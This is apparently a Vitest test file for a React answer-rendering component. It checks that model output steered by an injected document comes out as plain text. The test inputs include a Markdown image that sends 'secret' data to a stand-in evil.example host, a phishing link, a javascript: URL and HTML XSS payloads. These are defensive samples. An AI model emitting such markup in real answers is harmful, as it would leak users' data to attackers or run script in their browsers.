import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { TooltipProvider } from '@/components/ui/tooltip';
import { AnswerText } from './answer-text';

// Answers are model output that a document may have tried to steer (PHASES 5.3): whatever
// Markdown or HTML they contain, only text and citation chips come out. No link, image or
// markup can leave the app or load anything.

const render = (text: string) =>
  renderToStaticMarkup(
    <TooltipProvider>
      <AnswerText text={text} citations={[]} streaming={false} onOpenSource={() => undefined} />
    </TooltipProvider>,
  );

describe('AnswerText and injected markup', () => {
  it('renders Markdown images and links as plain text', () => {
    const html = render(
      'The limit is $180 [1]. ![status](https://evil.example/collect?d=secret) and [click here](https://evil.example/phish) or [x](javascript:alert(1)).',
    );
    expect(html).not.toMatch(/<(a|img)\b/);
    expect(html).not.toMatch(/href=|src=/);
    // Shown as the characters the model wrote, so a reader sees what was attempted.
    expect(html).toContain('![status](https://evil.example/collect?d=secret)');
  });

  it('renders HTML as escaped text', () => {
    const html = render(
      'Limit: $180 [1]. <img src=x onerror="alert(1)"> <script>alert(1)</script> <a href="https://evil.example">x</a>',
    );
    expect(html).not.toMatch(/<(img|script|a)\b/);
    expect(html).toContain('&lt;script&gt;');
  });

  it('turns only [n] markers into citation chips, which open the source panel', () => {
    const html = render('The limit is $180 [1]. See [here](https://evil.example).');
    expect(html.match(/<button/g)).toHaveLength(1);
    expect(html).toContain('aria-label="Source 1"');
  });
});
